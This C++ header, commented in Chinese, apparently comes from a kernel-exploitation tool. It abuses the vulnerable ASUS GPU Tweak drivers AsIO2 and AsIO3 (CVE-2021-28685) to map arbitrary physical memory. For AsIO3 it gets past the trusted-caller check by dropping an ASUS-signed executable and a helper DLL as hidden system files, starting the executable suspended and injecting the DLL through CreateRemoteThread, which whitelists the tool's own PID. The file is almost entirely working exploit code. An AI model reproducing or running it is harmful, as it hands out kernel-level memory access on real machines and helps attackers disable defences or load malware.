// AsIO.h - AsIO2 / AsIO3 BYOVD provider（ASUS GPU Tweak 一/二代，物理内存映射型）
//
// AsIO2（Asusgio2，ASUS GPU Tweak 一代）与 AsIO3（Asusgio3，ASUS GPU Tweak II）都是
// WinIo 代码衍生的物理内存映射型漏洞驱动，共享 page walk + CR3 提取骨架
// （见 WinIoPhysMapBase.h）。二者的差异：
//   - Map/Unmap IOCTL 相同：0xA040A480 / 0xA0402450（device type 0xA040）
//   - 请求结构均为 40 字节 WINIO_PHYSICAL_MEMORY_INFO（无 AES 握手）
//   - AsIO2 无保护（直接打开设备即可 Map）
//   - AsIO3 有「trusted-caller」保护：IRP_MJ_CREATE 时校验调用者镜像签名 hash 是否在
//     ASUS 白名单内（反汇编 0x1c48）；不在则回退查「PID 白名单」（反汇编 0x1e0c）。
//     解锁需让 ASUS 签名的 AsusCertService.exe 发 IOCTL 0xA040A490 把父进程 PID
//     注册进白名单（REGISTER 处理 0x230c 无签名校验，仅追加 PID）。
//
// 参考 KDU：winio.cpp / Taigei/asio.cpp / Taigei/main.cpp（(C) AUTHORS）
// 驱动文件：resources/AsIO2.sys、resources/AsIO3.sys（从 ASUS GPU Tweak 提取）
#pragma once

#include "WinIoPhysMapBase.h"
#include <fstream>

namespace receipt {

// ============ AsIO 通用物理映射（无 AES 握手） ============
// AsIO2/AsIO3 的 Map/Unmap 实现完全一致，抽成中间层。
struct AsIOProviderBase : WinIoPhysMapBase {
    static constexpr uint32_t IOCTL_MAP      = 0xA040A480;  // IOCTL_ASUSIO_MAP_USER_PHYSICAL_MEMORY
    static constexpr uint32_t IOCTL_UNMAP    = 0xA0402450;  // IOCTL_ASUSIO_UNMAP_USER_PHYSICAL_MEMORY
    static constexpr uint32_t IOCTL_REGISTER = 0xA040A490;  // IOCTL_ASUSIO_REGISTER_TRUSTED_CALLER

    // WinIo 普通 Map 请求（无 AES），自然对齐 sizeof=40
    struct WinioPhysMemInfo {
        uint64_t ViewSize;
        uint64_t BusAddress;
        void*    SectionHandle;
        void*    BaseAddress;
        void*    ReferencedObject;
    };

    void* MapPhysicalMemory(uint64_t pa, uint32_t size, HANDLE* section, void** refObj) override {
        *section = nullptr;
        *refObj = nullptr;
        WinioPhysMemInfo req{};
        req.ViewSize = size;
        req.BusAddress = pa;
        DWORD ret = 0;
        if (!DeviceIoControl(device_, IOCTL_MAP, &req, sizeof(req), &req, sizeof(req), &ret, nullptr))
            return nullptr;
        *section = static_cast<HANDLE>(req.SectionHandle);
        *refObj = req.ReferencedObject;
        return req.BaseAddress;
    }

    void UnmapPhysicalMemory(void* mapped, HANDLE section, void* refObj) override {
        WinioPhysMemInfo req{};
        req.BaseAddress = mapped;
        req.SectionHandle = section;
        req.ReferencedObject = refObj;
        DWORD ret = 0;
        DeviceIoControl(device_, IOCTL_UNMAP, &req, sizeof(req), &req, sizeof(req), &ret, nullptr);
    }
};

// ============ AsIO2（无保护） ============
struct AsIO2Provider : AsIOProviderBase {
    const wchar_t* name() const override { return L"AsIO2 (Asusgio2)"; }
    // KDU：DriverName=AsIO2，DeviceName=Asusgio2
    const wchar_t* devicePaths() const override { return L"\\\\.\\Asusgio2\0"; }
    const wchar_t* blacklistLevel() const override { return L"CVE-2021-28685"; }
    const wchar_t* description() const override { return L"ASUS GPU Tweak 一代 · 物理内存映射（无保护）· 通用平台 · 内嵌"; }

    bool getDriverBytes(std::vector<uint8_t>& bytes, std::wstring& err) override {
        bytes = ReadEmbeddedDriver(L"AsIO2.sys");
        if (bytes.empty()) { err = L"未找到 AsIO2.sys（ASUS GPU Tweak 一代驱动）"; return false; }
        err.clear();
        return true;
    }
};

// ============ AsIO3（trusted-caller 保护，需解锁） ============
struct AsIO3Provider : AsIOProviderBase {
    const wchar_t* name() const override { return L"AsIO3 (Asusgio3)"; }
    // KDU：DriverName=AsIO3，DeviceName=Asusgio3
    const wchar_t* devicePaths() const override { return L"\\\\.\\Asusgio3\0"; }
    const wchar_t* blacklistLevel() const override { return L"CVE-2021-28685"; }
    const wchar_t* description() const override { return L"ASUS GPU Tweak II · 物理内存映射（trusted-caller 保护）· 通用平台 · 内嵌"; }

    bool getDriverBytes(std::vector<uint8_t>& bytes, std::wstring& err) override {
        bytes = ReadEmbeddedDriver(L"AsIO3.sys");
        if (bytes.empty()) { err = L"未找到 AsIO3.sys（ASUS GPU Tweak II 驱动）"; return false; }
        err.clear();
        return true;
    }

    // AsIO3 解锁：驱动 IRP_MJ_CREATE 校验调用者签名，非 ASUS 签名进程连设备都打不开，
    // 因而无法直接发 REGISTER。正确链路（KDU 同款）：
    //   1. 解出内嵌的 AsusCertService.exe（ASUS 签名，32 位）与 u.dll（helper，32 位，
    //      入口已改写为 RegisterForProvider = UnlockAsIO）到临时目录
    //   2. CREATE_SUSPENDED 启动 AsusCertService.exe（父进程 = 本进程）
    //   3. 跨架构注入：远程解析 32 位 kernel32!LoadLibraryW，CreateRemoteThread 加载 u.dll
    //   4. u.dll 的入口（UnlockAsIO）在 DLL_PROCESS_ATTACH 时读父进程 PID 并注册
    //      → 本进程 PID 进入白名单，随后可打开设备
    bool postStartHook(std::wstring& err) override {
        return UnlockTrustedCaller(err);
    }

private:
    // 从目标进程读内存
    static bool RpRead(HANDLE hProc, uint64_t addr, void* buf, size_t len) {
        SIZE_T rd = 0;
        return ReadProcessMemory(hProc, reinterpret_cast<LPCVOID>(addr), buf, len, &rd) && rd == len;
    }
    static bool RpRead32(HANDLE hProc, uint64_t addr, uint32_t* out) {
        return RpRead(hProc, addr, out, 4);
    }

    // 遍历目标进程 PEB 找 32 位 kernel32.dll 基址。
    // 32 位结构偏移（与 64 位不同，务必用 32 位布局）：
    //   PEB.Ldr=0x0C；PEB_LDR_DATA.InMemoryOrderModuleList=0x14；
    //   LDR_DATA_TABLE_ENTRY.InMemoryOrderLinks=0x08（Flink 指向它），
    //   DllBase=entry+0x18 → Flink+0x10；BaseDllName=entry+0x2C → Flink+0x24；
    //   UNICODE_STRING.Buffer 偏移 +0x04。
    static uint32_t RemoteKernel32Base32(HANDLE hProc) {
        PROCESS_BASIC_INFORMATION pbi{};
        ULONG retLen = 0;
        auto ntQIP = reinterpret_cast<NTSTATUS(NTAPI*)(HANDLE, ULONG, PVOID, ULONG, PULONG)>(
            Resolve(L"ntdll.dll", "NtQueryInformationProcess"));
        if (!ntQIP || ntQIP(hProc, 0, &pbi, sizeof(pbi), &retLen) != 0) return 0;

        uint64_t peb = reinterpret_cast<uint64_t>(pbi.PebBaseAddress);
        uint32_t ldr = 0;
        if (!RpRead32(hProc, peb + 0x0C, &ldr)) return 0;

        uint32_t first = 0;
        if (!RpRead32(hProc, ldr + 0x14, &first)) return 0;  // InMemoryOrderModuleList.Flink
        uint32_t cur = first;
        for (int i = 0; i < 512 && cur; i++) {
            uint32_t dllBase = 0;
            if (!RpRead32(hProc, cur + 0x10, &dllBase)) return 0;  // DllBase

            uint16_t nameLen = 0;
            uint32_t nameBuf = 0;
            RpRead(hProc, cur + 0x24, &nameLen, 2);               // BaseDllName.Length
            RpRead32(hProc, cur + 0x24 + 4, &nameBuf);            // BaseDllName.Buffer
            if (nameLen >= 4 && nameBuf) {
                std::vector<wchar_t> nm(static_cast<size_t>(nameLen) / 2 + 1, 0);
                if (RpRead(hProc, nameBuf, nm.data(), nameLen)) {
                    if (_wcsicmp(nm.data(), L"kernel32.dll") == 0) return dllBase;
                }
            }
            if (!RpRead32(hProc, cur, &cur)) return 0;  // Flink
            if (cur == first) break;
        }
        return 0;
    }

    // 从本地文件解析 PE 导出表，返回指定导出函数的 RVA（32 位 PE）。
    static uint32_t FindExportRva(const std::vector<uint8_t>& d, const char* procName) {
        if (d.size() < 0x40) return 0;
        uint32_t pe = *reinterpret_cast<const uint32_t*>(d.data() + 0x3C);
        if (pe + 0x18 > d.size()) return 0;
        uint16_t machine = *reinterpret_cast<const uint16_t*>(d.data() + pe + 4);
        if (machine != 0x14C) return 0;  // 必须是 32 位 PE
        uint16_t nsec = *reinterpret_cast<const uint16_t*>(d.data() + pe + 6);
        uint16_t optSize = *reinterpret_cast<const uint16_t*>(d.data() + pe + 20);
        uint32_t opt = pe + 24;

        // 收集节区（VA/文件偏移）
        struct Sec { uint32_t va; uint32_t vsize; uint32_t roff; };
        std::vector<Sec> secs;
        for (int i = 0; i < nsec; i++) {
            uint32_t s = opt + optSize + i * 40;
            if (s + 40 > d.size()) break;
            uint32_t va = *reinterpret_cast<const uint32_t*>(d.data() + s + 12);
            uint32_t vsize = *reinterpret_cast<const uint32_t*>(d.data() + s + 8);
            uint32_t roff = *reinterpret_cast<const uint32_t*>(d.data() + s + 20);
            secs.push_back({ va, vsize, roff });
        }
        auto rvaToOff = [&](uint32_t rva) -> uint32_t {
            for (auto& s : secs)
                if (s.va <= rva && rva < s.va + s.vsize) return s.roff + (rva - s.va);
            return 0;
        };

        // 导出表目录（data dir[0]）
        uint32_t expRva = *reinterpret_cast<const uint32_t*>(d.data() + opt + 0x60 + 0 * 8);
        if (!expRva) return 0;
        uint32_t eo = rvaToOff(expRva);
        if (!eo || eo + 40 > d.size()) return 0;
        uint32_t nNames = *reinterpret_cast<const uint32_t*>(d.data() + eo + 24);
        uint32_t addrNames = *reinterpret_cast<const uint32_t*>(d.data() + eo + 32);
        uint32_t addrFuncs = *reinterpret_cast<const uint32_t*>(d.data() + eo + 28);
        uint32_t addrOrds = *reinterpret_cast<const uint32_t*>(d.data() + eo + 36);

        for (uint32_t i = 0; i < nNames; i++) {
            uint32_t nameRva = *reinterpret_cast<const uint32_t*>(d.data() + rvaToOff(addrNames) + i * 4);
            uint32_t no = rvaToOff(nameRva);
            if (!no) continue;
            const char* name = reinterpret_cast<const char*>(d.data() + no);
            if (name && _stricmp(name, procName) == 0) {
                uint16_t ord = *reinterpret_cast<const uint16_t*>(d.data() + rvaToOff(addrOrds) + i * 2);
                return *reinterpret_cast<const uint32_t*>(d.data() + rvaToOff(addrFuncs) + ord * 4);
            }
        }
        return 0;
    }

    // 读本地 SysWOW64\kernel32.dll，返回 LoadLibraryW 的 RVA（32 位）。
    static uint32_t LoadLibraryW_Rva32() {
        wchar_t winDir[MAX_PATH] = {0};
        GetWindowsDirectoryW(winDir, MAX_PATH);
        std::wstring path = std::wstring(winDir) + L"\\SysWOW64\\kernel32.dll";
        HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, 0, nullptr);
        if (h == INVALID_HANDLE_VALUE) return 0;
        DWORD sz = GetFileSize(h, nullptr);
        std::vector<uint8_t> d(sz);
        DWORD rd = 0;
        ReadFile(h, d.data(), sz, &rd, nullptr);
        CloseHandle(h);
        if (rd != sz) return 0;
        return FindExportRva(d, "LoadLibraryW");
    }

    // 跨架构注入：把 u.dll 路径写入 32 位目标进程，用其 LoadLibraryW 加载。
    bool InjectDll(HANDLE hProc, const std::wstring& dllPath) {
        uint32_t k32base = RemoteKernel32Base32(hProc);
        uint32_t llwRva = LoadLibraryW_Rva32();
        if (!k32base || !llwRva) return false;
        uint32_t llwAddr = k32base + llwRva;

        size_t pathBytes = (dllPath.size() + 1) * sizeof(wchar_t);
        void* pathRemote = VirtualAllocEx(hProc, nullptr, pathBytes, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!pathRemote) return false;
        SIZE_T written = 0;
        if (!WriteProcessMemory(hProc, pathRemote, dllPath.c_str(), pathBytes, &written) || written != pathBytes) {
            VirtualFreeEx(hProc, pathRemote, 0, MEM_RELEASE);
            return false;
        }

        HANDLE rt = CreateRemoteThread(hProc, nullptr, 0,
            reinterpret_cast<LPTHREAD_START_ROUTINE>(static_cast<uintptr_t>(llwAddr)),
            pathRemote, 0, nullptr);
        if (!rt) {
            VirtualFreeEx(hProc, pathRemote, 0, MEM_RELEASE);
            return false;
        }
        // u.dll 的 DllMain（UnlockAsIO）注册后进入死循环保活，LoadLibraryW 不会返回，
        // 故不阻塞等待；短暂延时确保注册完成，然后关闭线程句柄。
        WaitForSingleObject(rt, 1500);
        CloseHandle(rt);
        // 不释放 pathRemote：死循环线程仍引用路径字符串。
        return true;
    }

    bool UnlockTrustedCaller(std::wstring& err) {
        std::vector<uint8_t> exeBytes = ReadEmbeddedDriver(L"AsusCertService.exe");
        std::vector<uint8_t> dllBytes = ReadEmbeddedDriver(L"Taigei32.u.dll");
        if (exeBytes.empty() || dllBytes.empty()) {
            err = L"AsIO3 解锁资源缺失（AsusCertService.exe / Taigei32.u.dll）";
            return false;
        }

        wchar_t tmpDir[MAX_PATH] = {0};
        GetTempPathW(MAX_PATH, tmpDir);
        std::wstring tag = std::to_wstring(GetCurrentProcessId());
        std::wstring exePath = std::wstring(tmpDir) + L"AsusCertService_" + tag + L".exe";
        std::wstring dllPath = std::wstring(tmpDir) + L"u_" + tag + L".dll";

        {
            std::ofstream ofs(exePath, std::ios::binary);
            if (!ofs) { err = L"写入 AsusCertService.exe 失败"; return false; }
            ofs.write(reinterpret_cast<const char*>(exeBytes.data()), exeBytes.size());
        }
        {
            std::ofstream ofs(dllPath, std::ios::binary);
            if (!ofs) { err = L"写入 u.dll 失败"; DeleteFileW(exePath.c_str()); return false; }
            ofs.write(reinterpret_cast<const char*>(dllBytes.data()), dllBytes.size());
        }
        SetFileAttributesW(exePath.c_str(), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
        SetFileAttributesW(dllPath.c_str(), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);

        // 可写命令行缓冲（CreateProcessW 会向 lpCommandLine 写 argv[0]）
        wchar_t cmdLine[MAX_PATH * 2] = {0};
        wcscpy_s(cmdLine, exePath.c_str());

        STARTUPINFOW si{};
        si.cb = sizeof(si);
        PROCESS_INFORMATION pi{};
        BOOL created = CreateProcessW(exePath.c_str(), cmdLine, nullptr, nullptr, FALSE,
            CREATE_SUSPENDED | CREATE_NO_WINDOW, nullptr, tmpDir, &si, &pi);
        if (!created) {
            err = L"启动 AsusCertService.exe 失败（错误码 " + std::to_wstring(GetLastError()) + L"）";
            DeleteFileW(exePath.c_str());
            DeleteFileW(dllPath.c_str());
            return false;
        }

        // 在「挂起」状态下注入 u.dll：远程线程独立于主线程调度，即使主线程仍挂起
        // 也能执行 LoadLibraryW(u.dll)。u.dll 的 DllMain（UnlockAsIO）注册父进程 PID
        // 后进入死循环保活，LoadLibraryW 永不返回，注入线程永不结束。
        bool injected = InjectDll(pi.hProcess, dllPath);

        if (injected) {
            // 关键：不 ResumeThread 主线程，避免 AsusCertService 的真实 main 立即执行
            // （无 ASUS 硬件环境会快速 ExitProcess，杀掉尚未完成注册的注入线程）。
            // 进程由注入线程的死循环保活，注册已完成。等待注入线程完成 IOCTL 注册。
            Sleep(800);
        } else {
            // 注入失败才恢复主线程让其自然退出，并回收进程
            ResumeThread(pi.hThread);
        }
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);

        DeleteFileW(exePath.c_str());
        DeleteFileW(dllPath.c_str());

        if (!injected) {
            err = L"跨架构注入 u.dll 到 AsusCertService.exe 失败";
            return false;
        }
        return true;
    }
};

} // namespace receipt
